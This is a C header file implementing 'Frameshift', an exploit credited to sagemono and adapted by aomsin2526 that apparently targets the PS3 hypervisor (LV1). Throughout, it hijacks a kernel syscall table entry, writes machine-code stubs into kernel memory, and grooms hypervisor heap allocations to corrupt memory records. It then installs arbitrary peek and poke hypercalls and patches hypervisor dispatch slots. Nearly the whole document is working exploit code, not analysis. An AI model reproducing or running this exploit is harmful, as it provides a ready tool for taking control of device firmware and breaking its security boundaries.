/*
 * Frameshift LV1 exploit (header-only core)
 * Original: sagemono — https://github.com/sagemono/Frameshift (GPL-3.0)
 * Cleaned / integrated by aomsin2526
 */
#ifndef FRAMESHIFT_H
#define FRAMESHIFT_H

typedef unsigned long long u64;
typedef unsigned int u32;
typedef long long s64;
#define LV2 0x8000000000000000ULL

static inline __attribute__((always_inline)) u64 sys5(u64 n, u64 a, u64 b, u64 c, u64 d, u64 e)
{
	register u64 r3 __asm__("r3") = a, r4 __asm__("r4") = b, r5 __asm__("r5") = c, r6 __asm__("r6") = d, r7 __asm__("r7") = e, r11 __asm__("r11") = n;

	__asm__ volatile("sc" : "+r"(r3), "+r"(r4), "+r"(r5), "+r"(r6), "+r"(r7), "+r"(r11) :: "r0", "r8", "r9", "r10", "r12", "lr", "ctr", "xer", "cr0", "cr1", "cr5", "cr6", "cr7", "memory");
	return r3;
}

static u64 kpeek(u64 a) {
	return sys5(6, a, 0, 0, 0, 0);
}

static void kpoke(u64 a, u64 v) {
	sys5(7, a, v, 0, 0, 0);
}

static u64 mftb(void) {
	u64 t;
	__asm__ volatile("mftb %0" : "=r"(t));
	return t;
}

extern const unsigned char tramp1023[];
__asm__(
	".pushsection .text,\"ax\"\n"
	".globl tramp1023\n"
	"tramp1023:\n"
	"  mflr 0\n"
	"  stdu 1,-0x20(1)\n"
	"  std 0,0x10(1)\n"
	"  mr 11,3\n" // r3 = hc num
	"  mr 3,4\n  mr 4,5\n  mr 5,6\n  mr 6,7\n  mr 7,8\n  mr 8,9\n  mr 9,10\n"
	"  sc 1\n" // TRAP
	"  ld 0,0x10(1)\n"
	"  addi 1,1,0x20\n"
	"  mtlr 0\n"
	"  blr\n"
	".popsection\n"
);

//
// TODO 
// 

static u64 g_route_num;
static u64 g_slotA, g_slotB, g_oldA, g_oldB;

static const u64 GLOBAL_TABLES[] = { 0x363BE0ULL, 0x38A4E8ULL, 0x3B28F8ULL };

static int table_plausible(u64 tbl) {
	if ((tbl >> 40) != 0x800000) return 0;
	u64 first = kpeek(tbl + 1000ULL * 8);
	if ((first >> 40) != 0x800000) return 0;
	int same = 0;
	for (int i = 0; i < 23; i++)
		if (kpeek(tbl + (1000ULL + (u64)i) * 8) == first) same++;
	return same >= 8;
}

static int route_install(void) {
	u64 tbl = 0;

	volatile u64 pbuf = 0;

	if (sys5(8, 0x7777, 0x0024, (u64)(unsigned long)&pbuf, 0, 0) == 0 && ((u64)pbuf >> 40) == 0x800000) {
		u64 t = kpeek((u64)pbuf);
		if (table_plausible(t)) tbl = t;
	}

	for (unsigned i = 0; tbl == 0 && i < sizeof GLOBAL_TABLES / sizeof GLOBAL_TABLES[0]; i++) {
		u64 t = LV2 + GLOBAL_TABLES[i];
		if (table_plausible(t)) tbl = t;
	}

	if (tbl == 0) return -1;

	u64 v[23];

	for (int i = 0; i < 23; i++)
		v[i] = kpeek(tbl + (1000ULL + (u64)i) * 8);

	u64 eno = 0;
	int best = 0;

	for (int i = 0; i < 23; i++) {
		if ((v[i] >> 40) != 0x800000) continue;
		int c = 0;
		for (int j = 0; j < 23; j++) if (v[j] == v[i]) c++;
		if (c > best) { best = c; eno = v[i]; }
	}

	if (best < 8) return -1;

	u64 s = 0;

	for (int i = 0; i < 22; i++)
		if (v[i] == eno && v[i + 1] == eno) { s = 1000ULL + (u64)i; break; }
	if (s == 0) return -1;

	g_slotA = tbl + s * 8;
	g_slotB = tbl + (s + 1) * 8;
	g_oldA = kpeek(g_slotA);
	g_oldB = kpeek(g_slotB);
	kpoke(g_slotA, (u64)(unsigned long)tramp1023);
	kpoke(g_slotB, g_slotA);

	if (kpeek(g_slotB) != g_slotA || kpeek(g_slotA) != (u64)(unsigned long)tramp1023) {
		kpoke(g_slotA, g_oldA);
		kpoke(g_slotB, g_oldB);
		return -1;
	}

	g_route_num = s + 1;
	return 0;
}

static void route_restore(void) {
	if (!g_route_num) return;
	kpoke(g_slotA, g_oldA);
	kpoke(g_slotB, g_oldB);
	g_route_num = 0;
}

static u64 hc(u64 n, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5, u64 *o1, u64 *o2) {
	register u64

		r3 __asm__("r3") = n, r4 __asm__("r4") = a1,
		r5 __asm__("r5") = a2, r6 __asm__("r6") = a3,
		r7 __asm__("r7") = a4, r8 __asm__("r8") = a5,
		r9 __asm__("r9") = 0, r10 __asm__("r10") = 0,
		r11 __asm__("r11") = g_route_num;

	__asm__ volatile("sc" : "+r"(r3), "+r"(r4), "+r"(r5), "+r"(r6), "+r"(r7), "+r"(r8), "+r"(r9), "+r"(r10), "+r"(r11) :: "r0", "r12", "lr", "ctr", "xer", "cr0", "cr1", "cr5", "cr6", "cr7", "memory");
	if (o1) *o1 = r4;
	if (o2) *o2 = r5;

	return r3;
}

#define HC_ALLOC(size, shift, segp) hc(0, (size), (shift), 0, 0, 0, (segp), 0)
#define HC_FREE(seg) hc(13, (seg), 0, 0, 0, 0, 0, 0)

static void spin(u64 ticks)
{
	u64 t0 = mftb();
    while (mftb() - t0 < ticks) { }
}

#define LV2REAL 0x01000000ULL // 0x01000000 CEX/HFW, 0x08000000 DEX
#define REAL_TOC 0x35A038ULL
#define SEG_VT 0x3621D0ULL
#define HC182 0x309E48ULL
#define HC183 0x309E5CULL
#define PEEK_SIG 0xE9630018E96B0000ULL
#define POKE_SIG 0xE9630018E8030020ULL
#define REC_SIZE 28
#define ANCH_SIZE 0x4000ULL
#define AIM_DELTA 0x4014ULL
#define ANCHORS 12
#define WARMUP_DRAWS 48

#define BATCH_DRAWS 25
#define SZ0_CALLS 200
#define SPIN_TICKS 2400000ULL

#define SEAL_RECS 38
#define SEAL_OFF 0x3C00ULL
#define SEAL_TICKS 4500000ULL
#define SEAL_TAG 3ULL

// the shots: draws in batches of SZ0_CALLS / (PROBES + 1), a 16 KB probe after each
#define PROBES 7
#ifndef FRONTIER_GATE
#define FRONTIER_GATE 1
#endif

static u64 hc158(u64 vas, u64 grp, u64 hi, u64 lo, u64 *evh, u64 *evl) {
	register u64

		r3 __asm__("r3") = 158,
		r4 __asm__("r4") = vas,
		r5 __asm__("r5") = grp,
		r6 __asm__("r6") = hi,
		r7 __asm__("r7") = lo,
		r8 __asm__("r8") = 0,
		r9 __asm__("r9") = 0,
		r10 __asm__("r10") = 0,
		r11 __asm__("r11") = g_route_num;

	__asm__ volatile("sc" : "+r"(r3), "+r"(r4), "+r"(r5), "+r"(r6), "+r"(r7), "+r"(r8), "+r"(r9), "+r"(r10), "+r"(r11) :: "r0", "r12", "lr", "ctr", "xer", "cr0", "cr1", "cr5", "cr6", "cr7", "memory");

	if (evh) *evh = r5;
	if (evl) *evl = r6;

	return r3;
}

static u64 amb_refl(u64 amb, u64 *grp, u64 va) {
	u64 lo = (va & 0x3FFFFFFFFFFFF000ULL) | 2;
	u64 hi = ((va >> 12) << 7) | 1;
	u64 eh = 0, el = 0;

	hc158(amb, *grp, hi, lo, &eh, &el);
	u64 rc = hc158(amb, *grp, hi, lo, &eh, &el);

	*grp += 8;

	if (rc == 0 && (eh == hi || eh == (hi | 2ULL)))
		return el & ~0xFFFULL;
	return ~0ULL;
}

static void scrub_pages(u64 vt_ea, u64 desc_ea) {
	for (int q = 0; q < 512; q++) {
		kpoke(vt_ea + 8ULL * (u64)q, 0);
		kpoke(desc_ea + 8ULL * (u64)q, 0);
	}
}

static int frontier_ok(const u64 *anchor, int na) {
	if (!FRONTIER_GATE || na < 3) return 1;

	u64 amb = 0;
	hc(4, 0, 0, 0, 0, 0, &amb, 0);

	u64 g = 0x400;
	u64 r1 = amb_refl(amb, &g, anchor[na - 1]);
	u64 r2 = amb_refl(amb, &g, anchor[na - 2]);
	u64 r3 = amb_refl(amb, &g, anchor[na - 3]);

	if (r1 == ~0ULL && r2 == ~0ULL && r3 == ~0ULL)
		return 1;

	return (r1 != ~0ULL && r2 != ~0ULL && r3 != ~0ULL && r1 == r2 + 0x4000ULL && r2 == r3 + 0x4000ULL);
}

static u64 first_head(u64 c, u64 tag, u64 end) {
	for (u64 s = 0x20; s <= 0x3F00ULL; s += 0x10) {
		u64 p = c + s, h = 0;

		for (int n = 0; n < 512 && p < end; n++) {
			h = hc(182, p + 0x08ULL, 0, 0, 0, 0, 0, 0);
			if ((h & 0xFC00000000000002ULL) != tag) break;
			p += h & 0x03FFFFFFFFFFFFF0ULL;
		}

		if (p == end) return s;
	}

	return 0;
}

// 0  ok
// 1  setup failed before anything was installed
// 2  the straddle missed nothing was corrupted that i know of so just retry here
// 3  the stub ran but did not see both payloads
// 4  182 and 183 do not read back as peek and poke.
// 5  lv1s timer pointer did not read as a plausible addy
// 6  peek and poke are installed but the read/write test failed!

static inline int frameshift_install(void) {
	const u64 LV2_REAL = (u64)(LV2REAL);

	if (route_install() != 0) return 1;

	u64 pg_vt = 0, pg_cd = 0;

	for (u64 off = 0x400000; off < 0xA00000 && pg_cd == 0; off += 0x1000) {
		int clean = 1;
		for (int q = 0; q < 512; q++)
			if (kpeek(LV2 + off + 8ULL * (u64)q) != 0) { clean = 0; break; }

		if (!clean) continue;
		if (pg_vt == 0) pg_vt = off;

		else pg_cd = off;
	}

	if (pg_cd == 0) {
		route_restore();

		return 1;
	}

	const u64 VT_EA = LV2 + pg_vt, VT_REAL = LV2_REAL + pg_vt;
	const u64 DESC_EA = LV2 + pg_cd, DESC_REAL = LV2_REAL + pg_cd;
	const u64 DATA_EA = DESC_EA + 0x40, DATA_REAL = DESC_REAL + 0x40;
	const u64 STUB_EA = DESC_EA + 0x100, STUB_REAL = DESC_REAL + 0x100;
	const u64 MARK_EA = DATA_EA + 0x20;

	kpoke(DESC_EA + 0x00, STUB_REAL);
	kpoke(DESC_EA + 0x08, REAL_TOC);
	kpoke(DESC_EA + 0x10, 0);

	kpoke(DATA_EA + 0x00, 0x7FFFFFFFFFFFFFFEULL);
	kpoke(DATA_EA + 0x08, SEG_VT);

	kpoke(DATA_EA + 0x10, 0x0000000400000000ULL);
	kpoke(DATA_EA + 0x18, 0xFC00000000000000ULL);
	kpoke(DATA_EA + 0x20, 0);
	kpoke(DATA_EA + 0x28, 0xD1ULL);
	kpoke(DATA_EA + 0x48, 0xEEULL);
	kpoke(DATA_EA + 0x50, PEEK_SIG);
	kpoke(DATA_EA + 0x58, 0xF96300C0F96300C8ULL);
	kpoke(DATA_EA + 0x60, 0x4E80002000000000ULL);
	kpoke(DATA_EA + 0x68, POKE_SIG);
	kpoke(DATA_EA + 0x70, 0xF80B0000F96300C0ULL);
	kpoke(DATA_EA + 0x78, 0x4E80002000000000ULL);
	kpoke(DATA_EA + 0x80, 0);
	kpoke(DATA_EA + 0x88, 0);


	for (int i = 0; i < 512; i++)
		kpoke(VT_EA + 8ULL * (u64)i, DESC_REAL);

	{
		static const u64 STUB[] = {
			0x7C681B78F86A0030ULL, 0xE96A0008F9680000ULL, 0xE96A0010F9680008ULL,
			0x39280010F9280010ULL, 0xF928001839600000ULL, 0xF968FFF0E92800C8ULL,
			0xE98A00187D296038ULL, 0xE96A00287D295B78ULL, 0xF928FFF8E96A0000ULL,
			0xF96800207C0802A6ULL, 0xF821FFC1F8010020ULL, 0xF9010030F9410038ULL,
			0xF84100283C400035ULL, 0x6042A0383D60002BULL, 0x616BF24C7D6903A6ULL,
			0x4E800421E9010030ULL, 0xE9410038E8410028ULL, 0xE80100207C0803A6ULL,
			0x382100403D6D0000ULL, 0x396B9018E96B0000ULL, 0xF96800283D601337ULL,
			0x616BC0DE916A0020ULL, 0x3D20003061299E48ULL, 0x816A005091690000ULL,
			0x816A005491690004ULL, 0x816A005891690008ULL, 0x816A005C9169000CULL,
			0x816A006091690010ULL, 0xE9690000F96A0080ULL, 0x3D20003061299E5CULL,
			0x816A006891690000ULL, 0x816A006C91690004ULL, 0x816A007091690008ULL,
			0x816A00749169000CULL, 0x816A007891690010ULL, 0xE9690000F96A0088ULL,
			0x3D20003061299E48ULL, 0x7C00486C7C0004ACULL, 0x7C004FAC7C0004ACULL,
			0x4C00012C38600001ULL, 0x4E80002060000000ULL,
		};

		kpoke(STUB_EA, ((u64)(0x3D400000u | (u32)((DATA_REAL >> 16) & 0xFFFF)) << 32) | (u64)(0x614A0000u | (u32)(DATA_REAL & 0xFFFF)));

		for (unsigned k = 0; k < sizeof STUB / sizeof STUB[0]; k++)
			kpoke(STUB_EA + 8ULL + 8ULL * (u64)k, STUB[k]);
	}

	// fun part
	// solve for a ring start offset
	u64 aim_off = 0, aim_k = 0;
	int solved = 0;

	for (s64 m = (s64)((ANCH_SIZE - 128) / 128); m >= 0; m--) {
		u64 off = (u64)m * 128;

		if (off > AIM_DELTA || ((AIM_DELTA - off) % REC_SIZE) != 0) continue;
		u64 k = (AIM_DELTA - off) / REC_SIZE;
		if ((k + 1) * REC_SIZE > ANCH_SIZE) continue;

		int crosses = 0;

		for (u64 i = 1; i <= k; i++)
			if (((off + REC_SIZE * i) % ANCH_SIZE) == 0) { crosses = 1; break; }
		if (crosses) continue;

		aim_off = off; aim_k = k; solved = 1;

		break;
	}

	if (!solved) {
		scrub_pages(VT_EA, DESC_EA); route_restore();

		return 1;
	}

	// aim_tag is the only word of the record whose content to select
	const u64 aim_ring = (aim_k + 1) * REC_SIZE;
	const u64 aim_flags = (0x70ULL << 2) | (1ULL << 40);
	const u64 aim_tag = VT_REAL & 0xFFFFFFFFULL;

	for (int ci = 0; ci < WARMUP_DRAWS; ci++) {
		u64 q = 0;
		if (HC_ALLOC(0, 12, &q) != 0) break;
	}

	static u64 anchor[ANCHORS];
	static u64 real[ANCHORS];
	static u64 victim[SZ0_CALLS + 8];
    static u64 below[ANCHORS];    // the anchor each aimed arena sits above
    static u64 where[ANCHORS];    // and its real address, ~0 when the reflection will not say

	int won = 0, na = 0, nv = 0, nt = 0, spilled = 0, seen = 1, chain = 0;
	u64 amb = 0, grp = 0x400;
	hc(4, 0, 0, 0, 0, 0, &amb, 0);

	do {
		while (na < ANCHORS) {
			u64 seg = 0;
			if (HC_ALLOC(ANCH_SIZE, 14, &seg) != 0 || seg == 0) break;
			anchor[na] = seg;
			real[na] = seen ? amb_refl(amb, &grp, seg) : ~0ULL;
			na++;

			if (real[na - 1] == ~0ULL) seen = 0;
			else if (na >= 3 && real[na - 1] == real[na - 2] + ANCH_SIZE && real[na - 2] == real[na - 3] + ANCH_SIZE) { chain = 1; break; }
		}

		if (na < 2) { na = 0; break; }

		int np = chain ? (ANCHORS - na < PROBES ? ANCHORS - na : PROBES) : 0;

        int per = np ? BATCH_DRAWS : SZ0_CALLS, extra = 0;
		u64 top = real[na - 1];
		int ti = na - 1;

		for (int b = 0; ; b++) {
			int full = 0;

			for (int q = 0; q < per + (b < extra ? 1 : 0); q++) {
				u64 seg = 0;
				if (HC_ALLOC(0, 12, &seg) != 0) { full = 1; break; }
				victim[nv++] = seg;
			}

			if (full || b >= np) break;

			u64 seg = 0;
			if (HC_ALLOC(ANCH_SIZE, 14, &seg) != 0 || seg == 0) break;
			anchor[na] = seg;
			real[na] = amb_refl(amb, &grp, seg);
			na++;

			if (real[na - 1] == ~0ULL) break;

			if (real[na - 1] == top + 2 * ANCH_SIZE) { below[nt] = ti; where[nt] = top; nt++; }


			top = real[na - 1];
			ti = na - 1;
		}

		if (np == 0 && (chain || frontier_ok(anchor, na))) {
			below[0] = na - 1;
			where[0] = chain ? real[na - 1] : amb_refl(amb, &grp, anchor[na - 1]);
			nt = 1;
		}

		for (int j = 0; j < nt; j++) {
			u64 recs = 0;
			if (hc(241, 0, anchor[below[j]] + aim_off, aim_ring, aim_flags, aim_tag, 0, 0) == 0) {
				spin(SPIN_TICKS);
				hc(242, 0, 0, 0, 0, 0, &recs, 0);
			}

			if (recs >= aim_k) spilled |= 1 << j;
		}

		for (int j = 0; j < nt; j++)
			if (((spilled >> j) & 1) && where[j] == ~0ULL) where[j] = amb_refl(amb, &grp, anchor[below[j]]);
	} while (0);

	for (int q = nv - 1; q >= 0; q--) {
		if (victim[q] == 0) continue;
		HC_FREE(victim[q]);
		victim[q] = 0;
		if ((u32)(kpeek(MARK_EA) >> 32) == 0x1337C0DEu) { won = 1; break; }
	}

	for (int q = nv - 1; q >= 0; q--)
		if (victim[q]) { HC_FREE(victim[q]); victim[q] = 0; }

	spin(79800000ULL * 2);

	if (!won && spilled) {
		if ((u32)(kpeek(MARK_EA) >> 32) != 0x1337C0DEu) {
			for (int j = 0; j < nt; j++) {
				if (!((spilled >> j) & 1)) continue;

				for (int tries = 0; tries < 6; tries++) {
					u64 recs = 0;

					if (hc(241, 0, anchor[below[j]] + SEAL_OFF, SEAL_RECS * REC_SIZE, aim_flags | 2ULL, SEAL_TAG, 0, 0) != 0) break;
					spin(SEAL_TICKS);

					if (hc(242, 0, 0, 0, 0, 0, &recs, 0) != 0) break;

					if (recs > SEAL_RECS - 1) break;
				}

				if ((u32)(kpeek(MARK_EA) >> 32) == 0x1337C0DEu) break;
			}
		}


		if ((u32)(kpeek(MARK_EA) >> 32) == 0x1337C0DEu) won = 1;
	}

	if (won) {
		for (int j = 0; j < nt; j++) {
			if (!((spilled >> j) & 1) || where[j] == ~0ULL) continue;

			u64 x = where[j] + ANCH_SIZE;
			u64 h = hc(182, x + 0x08ULL, 0, 0, 0, 0, 0, 0);

			if (h == 0) {
				u64 tag = hc(182, x + 0x3FC8ULL, 0, 0, 0, 0, 0, 0) & 0xFC00000000000000ULL, s = 0;

				if (hc(182, x + 0x30ULL, 0, 0, 0, 0, 0, 0) == SEG_VT && (s = first_head(x + 0x20ULL, tag, x + 0x3FC0ULL)) != 0) {
					hc(183, x + 0x28ULL, tag | s | 1ULL, 0, 0, 0, 0, 0);
					hc(183, x + 0x08ULL, tag | 0x21ULL, 0, 0, 0, 0, 0);
                } else if ((s = first_head(x, tag, x + 0x3FC0ULL)) != 0)
					hc(183, x + 0x08ULL, tag | s | 1ULL, 0, 0, 0, 0, 0);
				else
					hc(183, x + 0x08ULL, SEAL_TAG, 0, 0, 0, 0, 0);
            } else if (h == SEAL_TAG && hc(182, x + 0x28ULL, 0, 0, 0, 0, 0, 0) == x + 0x20ULL) {
				u64 nh = hc(182, x + 0xD8ULL, 0, 0, 0, 0, 0, 0);
				hc(183, x + 0x08ULL, (nh & 0xFC00000000000000ULL) | 0xD1ULL, 0, 0, 0, 0, 0);

				if ((hc(182, x + 0x10ULL, 0, 0, 0, 0, 0, 0) >> 32) != 0) {
					hc(183, x + 0x10ULL, SEG_VT, 0, 0, 0, 0, 0);
					hc(183, x + 0x18ULL, 0, 0, 0, 0, 0, 0);
					hc(183, x + 0x20ULL, x + 0x20ULL, 0, 0, 0, 0, 0);
				}
			}
		}
	}

	for (int i = 0; i < na; i++) {
		int stay = 0;
		if (!won) for (int j = 0; j < nt; j++) stay |= ((spilled >> j) & 1) && below[j] == (u64)i;
		if (!stay && anchor[i]) { HC_FREE(anchor[i]); anchor[i] = 0; }
	}

	if (!won) { scrub_pages(VT_EA, DESC_EA); route_restore(); return 2; }

	if (kpeek(DATA_EA + 0x80) != PEEK_SIG || kpeek(DATA_EA + 0x88) != POKE_SIG) {
		scrub_pages(VT_EA, DESC_EA);
		route_restore();
		return 3;
	}


	if (hc(182, HC182, 0, 0, 0, 0, 0, 0) != PEEK_SIG || hc(182, HC183, 0, 0, 0, 0, 0, 0) != POKE_SIG) {
		scrub_pages(VT_EA, DESC_EA);
		route_restore();
		return 4;
	}

	u64 tp = hc(182, 0x373E50ULL, 0, 0, 0, 0, 0, 0);

	if (tp < 0x00500000ULL || tp >= 0x08000000ULL || (tp & 7)) {
		scrub_pages(VT_EA, DESC_EA);
		route_restore();
		return 5;
	}


	const u64 TEST = 0xBEEFBEEFBEEFBEEFULL;
	const u64 w6 = tp + 0x38ULL;
	const u64 w6_orig = hc(182, w6, 0, 0, 0, 0, 0, 0);

	u64 pr = hc(183, w6, TEST, 0, 0, 0, 0, 0);
	u64 back = hc(182, w6, 0, 0, 0, 0, 0, 0);


	{
		// bonus
		// install to hen pp slots
		const u64 HVTBL = 0x372D08ULL;
		const u64 B_PEEK = 0x130ULL;
		const u64 B_POKE = 0x140ULL;
		const u64 STUB = 0x2C8B80ULL;

		if (hc(182, B_PEEK, 0, 0, 0, 0, 0, 0) == 0
			&& hc(182, B_POKE, 0, 0, 0, 0, 0, 0) == 0
			&& hc(182, B_POKE + 8ULL, 0, 0, 0, 0, 0, 0) == 0
			&& hc(182, HVTBL + 34 * 8, 0, 0, 0, 0, 0, 0) == STUB
			&& hc(182, HVTBL + 35 * 8, 0, 0, 0, 0, 0, 0) == STUB) {
			hc(183, B_PEEK, 0xE86300004E800020ULL, 0, 0, 0, 0, 0);
			hc(183, B_POKE, 0xF883000038600000ULL, 0, 0, 0, 0, 0);
			hc(183, B_POKE + 8ULL, 0x4E80002000000000ULL, 0, 0, 0, 0, 0);
			hc(183, HVTBL + 34 * 8, B_PEEK, 0, 0, 0, 0, 0);
			hc(183, HVTBL + 35 * 8, B_POKE, 0, 0, 0, 0, 0);
		}
	}


	hc(183, w6, w6_orig, 0, 0, 0, 0, 0);

	int ok = (back == TEST && pr == w6);

	scrub_pages(VT_EA, DESC_EA);
	route_restore();

	return ok ? 0 : 6;
}
#endif /* FRAMESHIFT_H */
